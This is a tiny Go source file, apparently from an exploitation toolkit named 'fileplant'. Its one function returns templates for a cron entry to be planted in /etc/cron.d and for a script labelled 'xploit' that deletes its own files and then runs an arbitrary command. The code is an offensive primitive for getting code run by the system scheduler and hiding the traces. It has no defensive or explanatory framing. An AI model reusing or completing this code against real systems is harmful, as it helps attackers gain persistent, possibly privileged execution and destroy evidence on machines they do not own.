package fileplant
// uploaded to /etc/cron.d
func SelfRemovingCron() (string, string) {
	cron := "* * * * * %s /bin/sh %s\n"
	xploit := "#!/bin/sh\n\nrm -f %s\nrm -f %s\n%s\n"
	return cron, xploit
}
